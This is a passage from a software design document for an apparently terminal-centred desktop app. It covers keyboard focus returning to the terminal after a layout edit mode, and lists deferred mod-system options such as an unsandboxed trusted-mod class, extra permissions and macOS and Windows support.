| 7 | After a move, does the terminal get the focus back, also when the operator dragged another panel? | Agreed with Ines (design note 5.2): when the edit mode ends, the keyboard focus goes back to the terminal, if the rule `mayFocusTerminal` permits it (`ui/src/lib/focus.ts:33`). It does not depend on which panel moved. During the mode the terminal is inert and has no focus. With the overlay layer the terminal node does not move, so a layout switch out of the edit mode does not take the focus; if it does in WebKitGTK, the same rule applies (P2b step 2). Extended after P2b part 1 (T-49): the same rule after each layout change, not only at the end of the edit mode (11.4 rule 10). |

### 11.13 Later options, recorded and not designed

- A "trusted mod" class with no sandbox, as Herdr has (V4). The two example mods that the operator named run programs; a V1.0 mod cannot do what they do.
- A mod with no panel (a background mod).
- `terminal:read`, `terminal:write`, `messages:send`, `employees:write`, file access, programs.
- Keys that a mod sets. Items that a mod adds to the app bar.
- A second control next to the invoke key: done, control I1 (the isolation pattern, 11.6). The separate webview (candidate B of P7) stays a later option, with the two rules of 11.6.
- Art packs (V11). A token editor (design note 7.7). A gallery of mods.
- macOS and Windows (V13).
